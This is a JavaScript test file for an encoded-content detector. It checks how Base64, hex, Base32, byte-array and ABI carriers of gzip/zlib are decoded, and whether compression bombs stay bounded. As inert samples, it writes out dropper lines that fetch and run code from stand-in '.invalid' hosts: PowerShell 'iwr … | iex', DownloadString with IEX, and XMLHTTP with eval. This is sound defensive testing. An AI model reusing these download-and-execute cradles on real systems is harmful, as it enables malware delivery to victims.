'use strict';
// deobf-carriers.test.js — carriers kept on what they decode to
// (`_carrierEvidence` in src/decoders/base64-hex.js), the layouts read
// whole (ABI strings, reversed Base64, whole-file Base32, byte arrays),
// second-hand text (`SecondHand`, src/second-hand.js) and the scratchpad's
// Base32 / Base58 / Base85 operations. Every payload is inert: hosts under
// `.invalid`. Hostile inputs (bombs, megabytes of carrier, nested
// carriers, thousands of runs that look like a stream) are bounded here
// too: each case has a time it must finish in.

const test = require('node:test');
const assert = require('node:assert/strict');
const zlib = require('node:zlib');
const crypto = require('node:crypto');

const D = require('../../scripts/misc/deobf_depth.js');
const L = D.loadLoupe({ auto: true });

const URL = 'https://c2.example.invalid/next';
const SCRIPT = 'var u = "' + URL + '";\nnew ActiveXObject("WScript.Shell").Run("powershell -nop -w hidden -c iwr " + u + " | iex");\n';

async function scan(text, opts) {
  const det = new L.EncodedContentDetector();
  const t0 = Date.now();
  const findings = await det.scan(L.lfNormalize(text), new TextEncoder().encode(text), Object.assign({ fileType: 'txt', formatTag: 'plaintext' }, opts || {}));
  return { findings, ms: Date.now() - t0 };
}
function flat(findings) {
  const out = [];
  const walk = (l, d) => { for (const f of l || []) { if (!f) continue; out.push(Object.assign({ d }, f)); walk(f.innerFindings, d + 1); } };
  walk(findings, 0);
  return out;
}
const textOf = (f) => (f.decodedBytes instanceof Uint8Array ? Buffer.from(f.decodedBytes).toString('utf8') : '');
const holds = (findings, s) => flat(findings).some(f => textOf(f).includes(s) || (f.iocs || []).some(i => String(i.url).includes(s)));
const wrap = (s, n) => s.replace(new RegExp('.{1,' + n + '}', 'g'), '$&\n');
const b32 = (buf) => {
  const A = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ234567';
  let bits = 0, v = 0, out = '';
  for (const b of buf) { v = (v << 8) | b; bits += 8; while (bits >= 5) { out += A[(v >>> (bits - 5)) & 31]; bits -= 5; } }
  if (bits) out += A[(v << (5 - bits)) & 31];
  return out + '='.repeat((8 - out.length % 8) % 8);
};

// ── Carriers of compressed bytes ─────────────────────────────────────────

test('carriers: hex, Base64, URL-safe Base64, Base32 and byte arrays of gzip / zlib come back as a whole file', async () => {
  const gz = zlib.gzipSync(SCRIPT), zl = zlib.deflateSync(SCRIPT);
  const cases = {
    'hex of gzip': gz.toString('hex'),
    'hex of zlib, wrapped': wrap(zl.toString('hex'), 76),
    'upper-case hex of gzip': gz.toString('hex').toUpperCase(),
    'Base64 of zlib': zl.toString('base64'),
    'Base64 of zlib at best compression': zlib.deflateSync(SCRIPT, { level: 9 }).toString('base64'),
    'URL-safe Base64 of gzip': gz.toString('base64url'),
    'Base32 of the script': b32(Buffer.from(SCRIPT)),
    'Base32 of gzip, wrapped': wrap(b32(gz), 64),
    'decimal array of gzip': '[' + Array.from(gz).join(',') + ']',
    'PowerShell array of zlib': '$b = @(' + Array.from(zl).join(',') + ')',
  };
  for (const [name, text] of Object.entries(cases)) {
    const { findings } = await scan(text);
    assert.ok(holds(findings, URL), name + ': the URL comes back');
  }
});

test('carriers: a zlib stream in Base64 is high-confidence whatever its third character', () => {
  const det = new L.EncodedContentDetector();
  const prefixes = new Set();
  for (let i = 0; i < 64; i++) {
    for (const level of [1, 6, 9]) {
      const b64 = zlib.deflateSync(crypto.randomBytes(8).toString('hex') + SCRIPT.repeat(1 + (i % 3)), { level }).toString('base64');
      prefixes.add(b64.slice(0, 3));
      assert.ok(L.EncodedContentDetector.HIGH_CONFIDENCE_B64.some(h => b64.startsWith(h.prefix)), b64.slice(0, 3) + ' is listed');
    }
  }
  assert.ok(prefixes.size > 3, 'the streams start with several prefixes: ' + [...prefixes].join(' '));
  assert.ok(det);
});

test('carriers: what is not a payload stays out (hashes, keys, minified data, random bytes, a stream of noise)', async () => {
  const rnd = (n) => crypto.randomBytes(n);
  const cases = {
    'SHA-512 hex in a lock file': '"integrity": "sha512-' + rnd(64).toString('base64') + '",\n"hash": "' + rnd(64).toString('hex') + '"',
    'a key in hex': 'const KEY = "' + rnd(48).toString('hex') + '";',
    'random bytes as Base64': 'x = "' + rnd(600).toString('base64') + '"',
    'random bytes as hex': rnd(600).toString('hex'),
    'gzip of random bytes as hex': zlib.gzipSync(rnd(400)).toString('hex'),
    'zlib magic then noise as Base64': Buffer.concat([Buffer.from([0x78, 0x9c]), rnd(300)]).toString('base64'),
    'an array of pixel values': '[' + Array.from(rnd(400)).join(',') + ']',
    'upper-case words in prose': 'THE QUICK BROWN FOX JUMPS OVER THE LAZY DOG AND KEEPS ON RUNNING ALONG THE ROAD\nand more prose after it.',
  };
  for (const [name, text] of Object.entries(cases)) {
    const { findings } = await scan(text);
    const kept = flat(findings).filter(f => f.encoding !== 'finder-budget' && !f._incomplete);
    assert.deepEqual(kept.map(f => f.encoding + ':' + (f.hint || '')), [], name + ': nothing kept');
  }
});

test('carriers: a decompressed layer passes its children\'s severity and indicators up', async () => {
  const ps = 'powershell -nop -w hidden -enc ' + Buffer.from('iwr ' + URL + ' | iex', 'utf16le').toString('base64');
  const { findings } = await scan(zlib.gzipSync(ps + '\n' + ps).toString('base64'));
  const top = findings.find(f => f.encoding === 'Base64');
  assert.ok(top, 'the Base64 layer');
  const gz = (top.innerFindings || []).find(f => f.encoding === 'gzip');
  assert.ok(gz, 'its gzip layer');
  const inner = flat(gz.innerFindings);
  const worst = inner.reduce((a, f) => Math.max(a, { info: 1, medium: 2, high: 3, critical: 4 }[f.severity] || 0), 0);
  assert.ok(worst >= 2, 'the layers inside found something');
  assert.ok(({ info: 1, medium: 2, high: 3, critical: 4 })[gz.severity] >= worst, 'gzip layer is at least as severe as what it holds');
  assert.ok(gz.iocs.some(i => String(i.url).includes('c2.example.invalid')), 'and holds its indicators');
});

test('carriers: a gzip or zlib wrapper is not an archive on its own', async () => {
  const { findings } = await scan(zlib.gzipSync('just some ordinary words in a sentence, nothing to see here at all; ' .repeat(4)).toString('base64'));
  for (const f of flat(findings)) assert.notEqual(f.severity, 'medium', f.encoding + ' is not medium for plain words');
});

// ── Magics ───────────────────────────────────────────────────────────────

function tinyPe() {
  const b = Buffer.alloc(512);
  b.write('MZ', 0);
  b.writeUInt32LE(0x80, 0x3C);
  b.write('PE\0\0', 0x80, 'latin1');
  crypto.randomBytes(256).copy(b, 0x100);
  return b;
}

test('carriers: a PE in a byte array, and reversed Base64 of a PE, are read', async () => {
  const pe = tinyPe();
  const a = await scan('var b = [' + Array.from(pe).join(',') + '];');
  assert.ok(flat(a.findings).some(f => /PE Executable/.test((f.classification && f.classification.type) || '')), 'byte array of a PE');
  const rev = pe.toString('base64').split('').reverse().join('');
  const r = await scan(rev);
  const f = flat(r.findings).find(x => x.encoding === 'Base64 (reversed)');
  assert.ok(f, 'reversed Base64');
  assert.ok(/PE Executable/.test(f.classification.type), 'decodes to the PE');
  assert.equal(Buffer.from(f.decodedBytes).compare(pe), 0, 'byte for byte');
});

test('carriers: MZ alone is not a PE (no PE header where e_lfanew points)', () => {
  const det = new L.EncodedContentDetector();
  const b = Buffer.alloc(256); b.write('MZ', 0); b.writeUInt32LE(0x80, 0x3C);
  assert.equal(det._carrierEvidence(new Uint8Array(b)), null);
  b.writeUInt32LE(0xFFFFFFF0, 0x3C);
  assert.equal(det._carrierEvidence(new Uint8Array(b)), null, 'e_lfanew past the bytes');
  b.write('PE\0\0', 0x80, 'latin1'); b.writeUInt32LE(0x80, 0x3C);
  assert.equal(det._carrierEvidence(new Uint8Array(b)), 'PE executable');
});

// ── ABI-encoded strings ──────────────────────────────────────────────────

function abi(str) {
  const data = Buffer.from(str);
  const word = (n) => n.toString(16).padStart(64, '0');
  const pad = data.toString('hex').padEnd(Math.ceil(data.length / 32) * 64, '0');
  return '0x' + word(32) + word(data.length) + pad;
}

test('carriers: an eth_call answer (ABI string of Base64 of JavaScript) peels to the script', async () => {
  const answer = '{"jsonrpc":"2.0","id":1,"result":"' + abi(Buffer.from(SCRIPT).toString('base64')) + '"}';
  const { findings } = await scan(answer);
  const f = flat(findings).find(x => /ABI-encoded string/.test(x.hint || ''));
  assert.ok(f, 'the ABI string is read');
  assert.ok(holds(findings, URL), 'down to the script');
});

test('carriers: hostile ABI words (huge offset or length, padding not zero, short) are not read and do not throw', async () => {
  const w = (n) => (typeof n === 'string' ? n : n.toString(16)).padStart(64, '0');
  const body = Buffer.from('aGVsbG8gd29ybGQgaGVsbG8gd29ybGQgaGVsbG8=').toString('hex').padEnd(128, '0');
  const cases = [
    '0x' + w('ffffffffffffffffffffffffffffffff') + w(40) + body,
    '0x' + w(32) + w('ffffffffffffffff') + body,
    '0x' + w(32) + w(40) + body.slice(0, 80) + 'f'.repeat(48),
    '0x' + w(64) + w(40) + body,
    '0x' + w(33) + w(40) + body,
    '0x' + w(32).repeat(4000),
  ];
  for (const c of cases) {
    const det = new L.EncodedContentDetector();
    assert.doesNotThrow(() => det._findHexCandidates('{"result":"' + c + '"}', {}));
    assert.ok(!det._findHexCandidates('{"result":"' + c + '"}', {}).some(x => /ABI/.test(x.hint || '')), 'not an ABI string: ' + c.slice(0, 80));
  }
});

// ── Upper-case hex after 0x ─────────────────────────────────────────────

test('carriers: upper-case hex after 0x is not lost to a Base64 reading of the same span', async () => {
  const hex = Buffer.from("powershell -nop -w hidden -c IEX (New-Object Net.WebClient).DownloadString('" + URL + "')").toString('hex');
  for (const h of [hex.toUpperCase(), hex]) {
    const { findings } = await scan('Global $SCMD = BinaryToString("0x' + h + '")\n');
    assert.ok(flat(findings).some(f => f.encoding === 'Hex' && holds([f], URL)), 'the hex reading');
  }
});

// ── Second-hand text ─────────────────────────────────────────────────────

const REQ = 'GET https://www.example.invalid/js/loader.js?v=1 x=2 HTTP/1.1\r\nHost: www.example.invalid\r\nAccept: */*\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/102.0.0.0\r\n\r\n\r\n';
const RESP = 'HTTP/1.1 200 OK\r\nContent-Type: application/javascript\r\nContent-Length: 999\r\n\r\n';
const LOADER = 'var a = ["ht", "tps://c2.exa", "mple.inv", "alid/ne", "xt"];\nvar u = a.join("");\nvar x = new ActiveXObject("MSXML2.XMLHTTP"); x.open("GET", u, false); x.send(); eval(x.responseText);\n';

test('second-hand: the heads of a saved HTTP exchange are found, and only at the start', () => {
  const S = L.SecondHand;
  const t = REQ + RESP + LOADER;
  const h = S.http(t);
  assert.ok(h && t.slice(h.cut).startsWith('var a'), 'request then answer');
  assert.ok(S.http(RESP + LOADER), 'an answer alone');
  assert.equal(S.http(LOADER + '\n' + RESP + LOADER), null, 'an answer after a script is the script\'s text');
  assert.equal(S.http('GET is a word\nfoo: bar\n\nmore'), null, 'prose that starts with GET');
  assert.equal(S.http('HTTP/1.1 200 OK\nnot a header line\n\nbody'), null);
  const b = S.blankHttp(t);
  assert.equal(b.length, t.length, 'blanked in place');
  assert.ok(!/Accept|HTTP/.test(b.slice(0, h.cut)) && b.slice(h.cut) === LOADER);
  assert.equal(S.blankHttp(LOADER), LOADER);
});

// The format tag the host gives a text: the registry's detection, then
// the script sniff for plain text (as the page, the contents scan and
// the Node build do).
function tagOf(text, name) {
  const buf = Buffer.from(text);
  const R = L.RendererRegistry;
  const ctx = R.makeContext({ name: name || 'x.txt' }, buf.buffer.slice(buf.byteOffset, buf.byteOffset + buf.length));
  const hit = R.detect(ctx);
  const id = hit && hit.id ? hit.id : 'plaintext';
  return id === 'plaintext' ? (R._sniffScriptKind(ctx) || 'plaintext') : id;
}
const jsRows = (findings) => flat(findings).filter(f => f.encoding === 'JScript deobfuscation').map(f => f.severity + ' ' + (f.iocs || []).map(i => i.url).sort().join(','));

test('second-hand: a loader saved with its HTTP heads resolves as it does with them cut', async () => {
  const whole = REQ + RESP + LOADER;
  const a = await scan(whole, { formatTag: tagOf(whole) });
  const b = await scan(LOADER, { formatTag: tagOf(LOADER) });
  assert.ok(jsRows(b.findings).length, 'the loader resolves');
  assert.deepEqual(jsRows(a.findings), jsRows(b.findings));
});

// A head that is code: each of these runs as a script with its head
// (node runs the JavaScript one), and the evaluators read it as written.
const MARK = 'http://example.invalid/loupe-head-';
const pieces = (tag) => '["alid/loupe-h","http://exa","ead-' + tag + '","mple.inv"]';
const HEAD_IS_CODE = {
  'a request line that is an expression, a header that is a label, the status line in a comment': ['js', 'x.js',
    'GET /1/ HTTP/1.1\nXA:1\n\nvar p=' + pieces('js') + ';\nvar s=p[1]+p[3]+p[0]+p[2];\nWScript.Echo(s);\n/*\nHTTP/1.1 200 OK\nXEnd:*/\n\nvar GET, HTTP;\n'],
  'a script in a header line of a page': ['hta', 'x.hta',
    'HTTP/1.1 200 OK\nX-Note: <html><head><script language="JScript"> var p=' + pieces('hta') + '; var s=p[1]+p[3]+p[0]+p[2]; document.title=s; </script></head><body>x</body></html>\n\n<html><body>hello</body></html>\n'],
  'a VBScript on the request line': ['vbs', 'x.vbs',
    'GET = 1 : p = Array("alid/loupe-h","http://exa","ead-vbs","mple.inv") : s = p(1) & p(3) & p(0) & p(2) : WScript.Echo s : x = HTTP/1\n\nWScript.Echo "done"\n'],
};

test('second-hand: a head that is code is read as written (the cut only adds a reading)', async () => {
  for (const [name, [tag, file, text]] of Object.entries(HEAD_IS_CODE)) {
    assert.ok(L.SecondHand.http(text), name + ': the text has a head');
    const { findings } = await scan(text, { formatTag: tagOf(text, file), fileType: tag });
    assert.ok(holds(findings, MARK + tag), name + ': the marker comes back');
  }
});

test('second-hand: the sniff reads the text as written, and the cut never switches an evaluator off', async () => {
  const ps = 'GET / HTTP/1.1\n\n$p = @(' + pieces('ps').slice(1, -1) + ')\n$s = $p[1]+$p[3]+$p[0]+$p[2]\nWrite-Output $s\nHTTP/1.1 200 OK\n\n#!/bin/bash\necho "done"\nexit 0\n';
  assert.ok(L.SecondHand.http(ps), 'the text has a head');
  const tag = tagOf(ps, 'x.ps1');
  assert.notEqual(tag, 'bash', 'the tag is not the body\'s');
  const { findings } = await scan(ps, { formatTag: tag, fileType: 'ps1' });
  assert.ok(holds(findings, MARK + 'ps'), 'the PowerShell evaluator ran');
});

test('second-hand: hostile heads (a megabyte of header lines, a line of a megabyte, no end) are bounded', () => {
  const S = L.SecondHand;
  const many = 'HTTP/1.1 200 OK\n' + 'X-A: b\n'.repeat(200000) + '\nbody';
  const long = 'GET /' + 'a'.repeat(1 << 20) + ' HTTP/1.1\nHost: x\n\nbody';
  const noEnd = 'GET / HTTP/1.1\n' + 'X: y\n'.repeat(100);
  const bodyLines = 'POST / HTTP/1.1\nHost: x\n\n' + 'line\n'.repeat(1 << 18) + 'HTTP/1.1 200 OK\nA: b\n\nbody';
  for (const t of [many, long, noEnd, bodyLines]) {
    const t0 = Date.now();
    S.http(t); S.blankHttp(t);
    assert.ok(Date.now() - t0 < 500, 'bounded: ' + t.slice(0, 30));
  }
  assert.equal(S.http(many), null, 'more header lines than a head has');
  assert.equal(S.http(long), null, 'a request line past its length');
  const r = S.http(bodyLines);
  assert.ok(r && bodyLines.slice(r.cut).startsWith('line'), 'an answer past the request body\'s bound is not looked for');
});

test('second-hand: PowerShell and cmd.exe read a file with a head whole (their interpreters run past lines that fail)', async () => {
  const ps = 'GET / HTTP/1.1\nHost: www.example.invalid\n\n$u = "ht" + "tps://c2.exa" + "mple.invalid/next"; iex (New-Object Net.WebClient).DownloadString($u)\n';
  const { findings } = await scan(ps, { formatTag: 'ps1' });
  assert.ok(holds(findings, URL), 'the PowerShell evaluator read it');
  assert.equal(L.SecondHand.http('GET / HTTP/1.1\n$env:x=1; iex $x\n\nbody'), null, 'a script line is not a header');
});

test('second-hand: the cut reading runs after every reading as written (it cannot spend their budget)', async () => {
  // A bare request line JavaScript cannot parse, a PowerShell builder in
  // a block comment, then loops that spend the evaluator budget when the
  // cut text is run as JavaScript: PowerShell reads the text first.
  const loops = 'for (i = 0; ; i++) { s = String.fromCharCode(65 + i % 26) }\n'.repeat(14);
  const ps = '$p = @(' + pieces('ps').slice(1, -1) + ')\n$s = $p[1]+$p[3]+$p[0]+$p[2]\nWrite-Output $s\n';
  const text = 'GET /`x HTTP/1.1\n\n/*\n' + ps + '*/\n' + loops;
  assert.ok(L.SecondHand.http(text), 'the text has a head');
  const { findings } = await scan(text, { formatTag: tagOf(text, 'x.txt') });
  assert.ok(holds(findings, MARK + 'ps'), 'the PowerShell evaluator read it');
});

test('second-hand: the cut reading runs after the carriers of the text as written and what they decode to', async () => {
  // A request line JavaScript cannot parse, then a JavaScript stage in a
  // Base64 string (only the evaluator joins its URL), then loops that
  // spend the evaluator budget when the cut text is run as JavaScript.
  // The Base64 layer is the text as written: it is read as it is with no
  // head, before the cut reading.
  const loops = 'for (i = 0; ; i++) { s = String.fromCharCode(65 + i % 26) }\n';
  const stages = {
    js: 'var p = ' + pieces('b64js') + ';\nvar s = p[1]+p[3]+p[0]+p[2];\nnew ActiveXObject("MSXML2.XMLHTTP").open("GET", s);\n',
    ps: '$p = @(' + pieces('b64ps').slice(1, -1) + ')\n$s = $p[1]+$p[3]+$p[0]+$p[2]\niex (New-Object Net.WebClient).DownloadString($s)\n',
  };
  for (const [lang, stage] of Object.entries(stages)) {
    const b64 = Buffer.from(stage, lang === 'ps' ? 'utf16le' : 'utf8').toString('base64');
    for (const n of [5, 14]) {
      const text = 'GET /`x HTTP/1.1\n\nvar cfg = "' + b64 + '";\n' + loops.repeat(n);
      assert.ok(L.SecondHand.http(text), 'the text has a head');
      const { findings } = await scan(text, { formatTag: tagOf(text, 'x.txt') });
      assert.ok(holds(findings, MARK + 'b64' + lang), lang + ', ' + n + ' loops: the stage in Base64 was evaluated');
    }
  }
});

test('second-hand: a decoded layer with a head of its own is read as written only (its busy code costs no later stage)', async () => {
  // No head on the file. A carrier (Base64, hex, Base64 of gzip) of a
  // request line, then loops that spend the evaluator budget when run;
  // after it, a JavaScript stage in Base64 or hex whose URL only the
  // evaluator joins. As written the request line does not parse, so the
  // loops never run: the layer is read as any text, with no cut reading
  // of its own, and the stage after it keeps the file's budget.
  const loops = 'for (i = 0; ; i++) { s = String.fromCharCode(65 + i % 26) }\n'.repeat(5);
  const busy = 'GET /`x HTTP/1.1\n\n' + loops;
  const stage = 'var p = ' + pieces('layer') + ';\nvar s = p[1]+p[3]+p[0]+p[2];\nnew ActiveXObject("MSXML2.XMLHTTP").open("GET", s);\n';
  const layers = {
    base64: Buffer.from(busy).toString('base64'),
    hex: Buffer.from(busy).toString('hex'),
    'base64 of gzip': zlib.gzipSync(Buffer.from(busy), { mtime: 0 }).toString('base64'),
  };
  const stages = { base64: Buffer.from(stage).toString('base64'), hex: Buffer.from(stage).toString('hex') };
  for (const [ln, layer] of Object.entries(layers)) {
    for (const [sn, st] of Object.entries(stages)) {
      const text = 'var junk = "' + layer + '";\nvar cfg = "' + st + '";\n';
      assert.equal(L.SecondHand.http(text), null, 'the file has no head');
      const { findings } = await scan(text, { formatTag: tagOf(text, 'x.txt') });
      assert.ok(holds(findings, MARK + 'layer'), 'busy layer in ' + ln + ', stage in ' + sn + ': the stage was evaluated');
    }
  }
});

test('second-hand: when the text as written spent the evaluator budget, the file says its text behind the head was not read again', async () => {
  // An exchange whose script only the cut reading sees (Accept: */*
  // opens a block comment as written), then two Base64 carriers of loops
  // with no hiding shape: their inner scans spend the evaluator budget
  // quietly, before the cut reading.
  const head = 'GET /app.js HTTP/1.1\nHost: example.invalid\nAccept: */*\n\nHTTP/1.1 200 OK\nContent-Type: application/javascript\n\n';
  const stage = 'var p = ' + pieces('spent') + ';\nvar s = p[1]+p[3]+p[0]+p[2];\nnew ActiveXObject("MSXML2.XMLHTTP").open("GET", s);\n';
  const loops = 'for (i = 0; ; i++) { s = String.fromCharCode(65 + i % 26) }\n'.repeat(3);
  let blobs = '';
  for (let i = 0; i < 2; i++) blobs += '// blob' + i + ' "' + Buffer.from(loops + 'var z' + i + '=1;\n').toString('base64') + '"\n';
  const text = head + stage + blobs;
  assert.ok(L.SecondHand.http(text), 'the text has a head');
  const { findings } = await scan(text, { formatTag: tagOf(text, 'x.txt') });
  const notes = flat(findings).filter(f => f._incomplete && /HTTP head was not read a second time/.test(f._incomplete.what));
  assert.equal(notes.length, 1, 'one row says the cut reading was not made');
  assert.match(notes[0]._incomplete.why, /budget/);
  assert.equal(notes[0].severity, 'info');
  // With the budget left (no carriers of loops), the stage comes back.
  const plain = await scan(head + stage, { formatTag: tagOf(head + stage, 'x.txt') });
  assert.ok(holds(plain.findings, MARK + 'spent'), 'the cut reading reads the stage');
  assert.ok(!flat(plain.findings).some(f => f._incomplete), 'and says nothing was left unread');
});

// ── TypeScript ───────────────────────────────────────────────────────────

test('typescript: `import type from "…"` is JavaScript (a default import named type) and runs', async () => {
  const text = 'import type from "./x.mjs";\nvar p=' + pieces('ts') + ';\nvar s=p[1]+p[3]+p[0]+p[2];\nconsole.log(s, type);\n';
  const { findings } = await scan(text, { formatTag: 'js', fileType: 'mjs' });
  assert.ok(holds(findings, MARK + 'ts'), 'evaluated');
  for (const js of ['import type, { a } from "./x.mjs";', 'import type, * as ns from "./x.mjs";']) {
    const r = await scan(js + '\nvar p=' + pieces('ts') + ';\nvar s=p[1]+p[3]+p[0]+p[2];\nconsole.log(s, type);\n', { formatTag: 'js' });
    assert.ok(holds(r.findings, MARK + 'ts'), js + ' is JavaScript too');
  }
});

test('typescript: whenever the evaluator steps aside for TypeScript, the note is there', async () => {
  // (No dropper's shapes at all.)
  for (const ts of ['import type X from "./x";\nconst a: string = "b";\n', 'interface Opts { url: string }\nexport type Y = Opts;\nlet n: number = 1;\n']) {
    const { findings } = await scan(ts, { formatTag: 'js' });
    const notes = flat(findings).filter(f => f._incomplete).map(f => f.hint || '');
    assert.ok(notes.some(n => /TypeScript/.test(n)), JSON.stringify(ts) + ': ' + JSON.stringify(notes));
  }
});

test('typescript: named and not run', async () => {
  // (Obfuscated: five _0x names, so the file has a dropper's shapes.)
  const ts = 'import type { X } from "./x";\ninterface Opts { url: string }\nconst _0x1a2b: string = "ht" + "tp://c2.exa" + "mple.invalid/next";\nconst _0x1a2c = _0x1a2b, _0x1a2d = _0x1a2c, _0x1a2e = _0x1a2d;\nfunction run(o: Opts): void { eval(o.url + _0x1a2e); }\nexport const f = (a: number): number => a + 1;\n';
  const { findings } = await scan(ts, { formatTag: 'js' });
  const notes = flat(findings).filter(f => f._incomplete).map(f => f.hint || '');
  assert.ok(notes.some(n => /TypeScript/.test(n)), 'a note names it: ' + JSON.stringify(notes));
  assert.ok(!flat(findings).some(f => f.encoding === 'JScript deobfuscation'), 'not evaluated');
});

// ── Hostile carriers ─────────────────────────────────────────────────────

test('hostile: a carrier of a compression bomb is bounded by the inflate caps', async () => {
  const bomb = zlib.gzipSync(Buffer.alloc(64 * 1024 * 1024, 0x41), { level: 9 });
  for (const text of [bomb.toString('hex'), bomb.toString('base64'), '[' + Array.from(bomb.subarray(0, 4000)).join(',') + ']']) {
    const { ms } = await scan(text);
    assert.ok(ms < 8000, 'finished in ' + ms + ' ms');
  }
});

test('hostile: megabytes of carrier, one long Base32 run, nested carriers, many runs that look like streams', async () => {
  const gz = zlib.gzipSync(SCRIPT);
  const cases = {
    '4 MB of hex of random bytes': crypto.randomBytes(2 << 20).toString('hex'),
    '4 MB of hex of gzip text': zlib.gzipSync(crypto.randomBytes(1 << 20).toString('base64')).toString('hex').slice(0, 4 << 20),
    'one Base32 run of 3 MB': b32(crypto.randomBytes(1800000)),
    'nested: hex of Base64 of gzip of hex of gzip': Buffer.from(zlib.gzipSync(zlib.gzipSync(SCRIPT).toString('hex')).toString('base64')).toString('hex'),
    '20,000 hex runs that start like gzip': Array.from({ length: 20000 }, () => '1f8b0800000000000003' + crypto.randomBytes(30).toString('hex')).join(' x '),
    '20,000 Base64 runs that start like zlib': Array.from({ length: 20000 }, () => Buffer.concat([Buffer.from([0x78, 0x9c]), crypto.randomBytes(60)]).toString('base64')).join(' + '),
    '5,000 byte arrays that start like gzip': Array.from({ length: 5000 }, () => '[' + [31, 139, 8, 0, 0, 0, 0, 0, 0, 3, ...crypto.randomBytes(20)].join(',') + ']').join(';'),
    'a gzip of gzip of gzip of gzip': zlib.gzipSync(zlib.gzipSync(zlib.gzipSync(zlib.gzipSync(SCRIPT)))).toString('hex'),
  };
  for (const [name, text] of Object.entries(cases)) {
    const { findings, ms } = await scan(text);
    assert.ok(ms < 10000, name + ': ' + ms + ' ms');
    assert.ok(Array.isArray(findings));
  }
  assert.ok(gz.length);
});

test('hostile: the carrier probe is capped per file', () => {
  const det = new L.EncodedContentDetector();
  det._finderBudget = { start: 0, ms: 0 };
  const stream = new Uint8Array(zlib.gzipSync(SCRIPT));
  let kept = 0;
  for (let i = 0; i < 3000; i++) if (det._carrierEvidence(stream)) kept++;
  assert.ok(kept >= 1000 && kept < 3000, 'probes stop after the cap: ' + kept);
});

test('probes: runs that cannot be a stream by their first block cost no probe', async () => {
  const real = zlib.gzipSync(SCRIPT);
  // A gzip header, then a deflate block of the reserved type, a stored
  // block whose length is not its complement's, or a dynamic block with
  // more codes than deflate has: never a stream.
  const decoys = [
    (i) => Buffer.from([0x1f, 0x8b, 8, 0, i & 255, (i >> 8) & 255, 0, 0, 0, 3, 0x07, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0]),
    (i) => Buffer.from([0x1f, 0x8b, 8, 0, i & 255, (i >> 8) & 255, 0, 0, 0, 3, 0x00, 5, 0, 5, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0]),
    (i) => Buffer.from([0x1f, 0x8b, 8, 0, i & 255, (i >> 8) & 255, 0, 0, 0, 3, 0xfd, 0x1f, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0]),
  ];
  for (const decoy of decoys) {
    const hex = Array.from({ length: 2100 }, (_, i) => 'd = "' + decoy(i).toString('hex') + '"');
    const b64 = Array.from({ length: 2100 }, (_, i) => 'd = "' + decoy(i).toString('base64') + '"');
    for (const [name, text] of [['hex decoys, a hex carrier', hex.join('\n') + '\nx = "' + real.toString('hex') + '"\n'],
      ['Base64 decoys, a byte array', b64.join('\n') + '\nvar x = [' + Array.from(real).join(',') + '];\n']]) {
      const { findings } = await scan(text);
      assert.ok(holds(findings, URL), name + ': the carrier is found');
      assert.ok(!flat(findings).some(f => f.encoding === 'finder-budget'), name + ': no probe was spent on them');
    }
  }
});

test('probes: carriers left unprobed past the cap are counted in the budget row', async () => {
  // Sound streams of random bytes: each spends a probe.
  const n = 2100;
  const decoys = Array.from({ length: n }, () => 'd = "' + zlib.gzipSync(crypto.randomBytes(24)).toString('hex') + '"');
  const real = zlib.gzipSync(SCRIPT);
  for (const tail of ['x = "' + real.toString('hex') + '"', 'var x = [' + Array.from(real).join(',') + '];', 'b = "' + b32(real) + '"']) {
    const { findings } = await scan(decoys.join('\n') + '\n' + tail + '\n');
    const row = flat(findings).find(f => f.encoding === 'finder-budget' && /not inflated/.test(f.hint || ''));
    assert.ok(row, tail.slice(0, 12) + ': the row is there');
    const m = /([\d,]+) more run/.exec(row.hint);
    assert.ok(m && +m[1].replace(/,/g, '') >= n + 1 - 2048, 'it counts them: ' + row.hint);
  }
});

test('streams: a stream cut short gives what it had and says it was cut', async () => {
  const gz = zlib.gzipSync(Buffer.from(SCRIPT.repeat(20)));
  const cut = gz.subarray(0, Math.floor(gz.length * 0.7));
  for (const text of [cut.toString('hex'), 'd="' + cut.toString('base64') + '"\n']) {
    const { findings } = await scan(text);
    const layer = flat(findings).find(f => f.encoding === 'gzip');
    assert.ok(layer, 'a gzip layer');
    assert.ok(/cut short/.test(layer.hint || ''), 'it says it was cut: ' + layer.hint);
    assert.ok(holds(findings, URL), 'what it had comes back');
    assert.notEqual(findings[0].severity, 'info', 'rated on what it holds');
  }
});

test('streams: a compression layer inside a compression layer is inflated', async () => {
  for (const [n, enc] of [[2, 'base64'], [5, 'hex']]) {
    let b = Buffer.from(SCRIPT);
    for (let i = 0; i < n; i++) b = zlib.gzipSync(b);
    const { findings } = await scan('d="' + b.toString(enc) + '"\n');
    assert.ok(holds(findings, URL), n + ' gzips: the script comes back');
    assert.notEqual(findings[0].severity, 'info', n + ' gzips: rated on what they hold');
  }
});

test('streams: decompressed text that starts like a zlib header is scanned as text', async () => {
  // `x^` is 78 5E, `x` and a two-byte UTF-8 letter can be 78 DA, and a
  // UTF-16LE text can start with U+9C78 (78 9C): each is a zlib header,
  // none of them inflates, and the text is still read.
  const MK = 'http://example.invalid/loupe-xhat';
  const inner = 'var s = "' + Buffer.from(MK).toString('base64') + '";\nvar note = "a decoded layer that holds base64 of a marker url";\n'.repeat(2);
  const texts = {
    'x^ (78 5E)': Buffer.from('x^2 + y^2 = r^2; see the next stage below\n' + inner),
    'x^= (78 5E)': Buffer.from('x^=k; the key is folded in below\n' + inner),
    'x and an Arabic letter (78 DA)': Buffer.from('x\u0688 is a variable name here\n' + inner),
    'UTF-16LE starting with U+9C78 (78 9C)': Buffer.from('\u9C78 is the first word\n' + inner, 'utf16le'),
  };
  for (const [name, buf] of Object.entries(texts)) {
    assert.equal(buf[0], 0x78, name + ': starts like zlib');
    assert.equal(((buf[0] << 8) | buf[1]) % 31, 0, name + ': a valid zlib header check');
    for (const [z, zn] of [[zlib.gzipSync, 'gzip'], [zlib.deflateSync, 'zlib']]) {
      const { findings } = await scan('payload = "' + z(buf).toString('base64') + '"\n');
      assert.ok(holds(findings, MK), name + ' in ' + zn + ': the Base64 URL inside is found');
    }
  }
});

test('wrapped hex: a short line after the block is not taken unless the block is whole lines', async () => {
  const text = Buffer.from('var target = "' + URL + '"; WScript.Echo(target); // a little text to make it longer than two lines of hex').toString('hex');
  const gz = zlib.gzipSync(Buffer.from(SCRIPT.repeat(2))).toString('hex');
  for (const [name, hex] of [['hex of text', text], ['hex of gzip', gz]]) {
